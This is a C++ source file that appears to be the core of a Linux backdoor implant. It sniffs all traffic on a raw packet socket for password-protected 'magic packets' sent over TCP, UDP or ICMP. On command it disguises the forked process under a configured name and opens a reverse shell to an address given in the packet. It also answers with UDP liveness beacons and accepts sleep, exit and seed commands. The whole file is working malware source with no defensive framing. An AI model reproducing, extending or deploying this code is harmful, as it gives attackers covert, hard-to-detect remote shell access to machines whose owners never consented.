#include "main.hpp"
#include "magic.hpp"
#include "handle.hpp"
#include "stealth.hpp"
#include "tty.hpp"

#include "mdk_v0.1.0.hpp"

#include <string>
#include <sstream>
#include <unistd.h>
#include <vector>
#include <sys/socket.h>
#include <sys/wait.h>
#include <linux/filter.h>
#include <arpa/inet.h>
#include <linux/ip.h>
#include <linux/ipv6.h>
#include <linux/tcp.h>
#include <linux/udp.h>
#include <linux/icmp.h>
#include <linux/icmpv6.h>
#include <linux/if_ether.h>
#include <unistd.h>

/*
 * tcpdump -dd 'tcp or udp or icmp or icmp6'
 */

void bpf_handle() {
    sock_fprog filter;
    sock_filter bpf[] = {
        { 0x28, 0,  0,  0x0000000c },
        { 0x15, 0,  4,  0x00000800 },
        { 0x30, 0,  0,  0x00000017 },
        { 0x15, 10, 0,  0x00000006 },
        { 0x15, 9,  0,  0x00000011 },
        { 0x15, 8,  9,  0x00000001 },
        { 0x15, 0,  8,  0x000086dd },
        { 0x30, 0,  0,  0x00000014 },
        { 0x15, 5,  0,  0x00000006 },
        { 0x15, 0,  2,  0x0000002c },
        { 0x30, 0,  0,  0x00000036 },
        { 0x15, 2,  0,  0x00000006 },
        { 0x15, 1,  0,  0x00000011 },
        { 0x15, 0,  1,  0x0000003a },
        { 0x6,  0,  0,  0x00040000 },
        { 0x6,  0,  0,  0x00000000 },
    };

    filter.len = sizeof(bpf) / sizeof(bpf[0]);
    filter.filter = bpf;

    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 1) {
        return;
    }

    if (setsockopt(sock, SOL_SOCKET, SO_ATTACH_FILTER, &filter, sizeof(filter)) < 0) {
        close(sock);
        return;
    }

    while (1) {
        unsigned char buffer[4096];
        // memset(buffer, 0, sizeof(buffer));
        (void)mdk::c_memset(buffer, 0, sizeof(buffer));
        ssize_t n = recvfrom(sock, buffer, sizeof(buffer), 0x0, NULL, NULL);

        if (n <= (ssize_t)(sizeof(ethhdr))) { continue; }

        ethhdr* eth = (ethhdr*)buffer;
        iphdr* ipv4 = NULL;
        ipv6hdr* ipv6 = NULL;

        tcphdr* tcp = NULL;
        udphdr* udp = NULL;
        icmphdr* icmpv4 = NULL;
        icmp6hdr* icmpv6 = NULL;

        magic_packet* mp = NULL;

        switch (ntohs(eth->h_proto)) {
            case ETH_P_IP: {
                // IPv4

                ipv4 = (iphdr*)(buffer + sizeof(ethhdr));
                if (n <= (ssize_t)(
                    sizeof(ethhdr)
                    +sizeof(iphdr)
                )) { continue; }

                if (ipv4->version != 4) { continue; }
                if (ipv4->ihl < 5) { continue; }

                size_t ipv4_len = (size_t)(n - sizeof(ethhdr));
                size_t header_len = ipv4->ihl * 4;
                size_t total_len = ntohs(ipv4->tot_len);

                if (ipv4_len < header_len) { continue; }
                if (total_len < header_len) { continue; }
                if (ipv4_len < total_len) { continue; }

                switch (ipv4->protocol) {
                    case IPPROTO_TCP: {
                        tcp = (tcphdr*)((char*)ipv4 + (ipv4->ihl*4));
                        if (n <= (ssize_t)(
                            sizeof(ethhdr)
                            +sizeof(iphdr)
                            +sizeof(tcphdr)
                        )) { continue; }
                        mp = (magic_packet*)((char*)tcp + tcp->doff*4);
                        break;
                    }
                    case IPPROTO_UDP: {
                        udp = (udphdr*)((char*)ipv4 + (ipv4->ihl*4));
                        if (n <= (ssize_t)(
                            sizeof(ethhdr)
                            +sizeof(iphdr)
                            +sizeof(udphdr)
                        )) { continue; }
                        mp = (magic_packet*)((char*)udp + sizeof(udphdr));
                        break;
                    }
                    case IPPROTO_ICMP: {
                        icmpv4 = (icmphdr*)((char*)ipv4 + (ipv4->ihl*4));
                        if (n <= (ssize_t)(
                            sizeof(ethhdr)
                            +sizeof(iphdr)
                            +sizeof(icmphdr)
                        )) { continue; }
                        mp = (magic_packet*)((char*)icmpv4 + sizeof(icmphdr));
                        break;
                    }
                    default: continue;
                }

                break;
            }
            case ETH_P_IPV6: {
                // IPv6

                ipv6 = (ipv6hdr*)(buffer + sizeof(ethhdr));
                if (n <= (ssize_t)(
                    sizeof(ethhdr)
                    +sizeof(ipv6hdr)
                )) { continue; }

                if (ipv6->version != 6) { continue; }
                if ((size_t)ntohs(ipv6->payload_len) > (size_t)(
                    n
                    -sizeof(ethhdr)
                    -sizeof(ipv6hdr)
                )) { continue; }
                
                switch (ipv6->nexthdr) {
                    case IPPROTO_TCP: {
                        tcp = (tcphdr*)((char*)ipv6 + sizeof(ipv6hdr));
                        if (n <= (ssize_t)(
                            sizeof(ethhdr)
                            +sizeof(ipv6hdr)
                            +sizeof(tcphdr)
                        )) { continue; }
                        mp = (magic_packet*)((char*)tcp + tcp->doff*4);
                        break;
                    }
                    case IPPROTO_UDP: {
                        udp = (udphdr*)((char*)ipv6 + sizeof(ipv6hdr));
                        if (n <= (ssize_t)(
                            sizeof(ethhdr)
                            +sizeof(ipv6hdr)
                            +sizeof(udphdr)
                        )) { continue; }
                        mp = (magic_packet*)((char*)udp + sizeof(udphdr));
                        break;
                    }
                    case IPPROTO_ICMPV6: {
                        icmpv6 = (icmp6hdr*)((char*)ipv6 + sizeof(ipv6hdr));
                        if (n <= (ssize_t)(
                            sizeof(ethhdr)
                            +sizeof(ipv6hdr)
                            +sizeof(icmp6hdr)
                        )) { continue; }
                        mp = (magic_packet*)((char*)icmpv6 + sizeof(icmp6hdr));
                        break;
                    }
                    default: continue;
                }

                break;
            }
            default: continue;
        }

        if (ipv4 == NULL && ipv6 == NULL) { continue; }
        if (
            tcp == NULL &&
            udp == NULL &&
            icmpv4 == NULL &&
            icmpv6 == NULL
        ) { continue; }

        if (mp == NULL) { continue; }
        
        if (mp) {
            if (mdk::c_strncmp(mp->password, CFG_PASSWORD, sizeof(PASSWORD)) != 0) { continue; }
            switch (mp->cmd) {
                case SHELL: {
                    pid_t pid = fork();
                    if (pid < 0) { continue; }
                    if (pid != 0) {
                        // Parent Process Block
                        waitpid(pid, NULL, WNOHANG);
                        break;
                    } else {
                        set_process_name(g_argc, g_argv, CFG_FORK_PROCESS_NAME);
                        
                        in_addr_t   server      = static_cast<in_addr_t>(mp->param_5);  
                        in_port_t   port        = static_cast<in_port_t>(mp->param_3);
                        
                        sockaddr_in remote;

                        // bzero(&remote, sizeof(remote));
                        (void) mdk::c_memset(&remote, 0, sizeof(remote));
                        int sock = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
                        if (sock < 0) {
                            exit(0);
                        }

                        timeval tv;
                        tv.tv_sec  = 3;
                        tv.tv_usec = 0;

                        if (setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv)) < 0) {
                            close(sock);
                            exit(0);
                        }

                        remote.sin_family       = AF_INET;
                        remote.sin_port         = port;
                        remote.sin_addr.s_addr  = server;

                        if (connect(sock, (sockaddr *)&remote, sizeof(remote)) == -1) {
                            close(sock);
                            exit(0);
                        }

                        (void)spawn_tty(sock);

                        exit(0);
                    }
                    break;
                }
                case CLOSE: {
                    exit(0);
                }
                case SLEEP: {
                    // int duration = (int)mp->param_1;
                    int duration = static_cast<int>(mp->param_1);
                    // sleep with stack/heap encryption
                    sleep(duration);
                    break;
                }
                case ALIVE: {
                    pid_t pid = fork();
                    if (pid < 0) { continue; }
                    if (pid != 0) {
                        // Parent Process Block
                        waitpid(pid, NULL, WNOHANG);
                        break;
                    } else {
                        set_process_name(g_argc, g_argv, CFG_FORK_PROCESS_NAME);
                        // in_addr_t server    = (in_addr_t)mp->param_5;
                        // in_port_t port      = (in_port_t)mp->param_3;
                        in_addr_t   server      = static_cast<in_addr_t>(mp->param_5);
                        in_port_t   port        = static_cast<in_port_t>(mp->param_3);

                        sockaddr_in remote;

                        // bzero(&remote, sizeof(remote));
                        (void) mdk::c_memset(&remote, 0, sizeof(remote));
                        int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
                        if (sock < 0) {
                            exit(0);
                        }

                        timeval tv;
                        tv.tv_sec  = 3;
                        tv.tv_usec = 0;

                        if (setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv)) < 0) {
                            close(sock);
                            exit(0);
                        }

                        remote.sin_family       = AF_INET;
                        remote.sin_port         = port;
                        remote.sin_addr.s_addr  = server;

                        ssize_t s_len = sendto(sock, "1", 1, 0, (sockaddr*)&remote, sizeof(remote));

                        if (s_len < 0) {
                            close(sock);
                            exit(0);
                        }

                        close(sock);
                        exit(0);
                    }
                    break;
                }
                case SYNCR: {
                    // unsigned int seed = (unsigned int)mp->param_2;
                    unsigned int seed = static_cast<unsigned int>(mp->param_2);
                    srand(seed);
                    break;
                }
            }
        }
    }
    
    close(sock);
}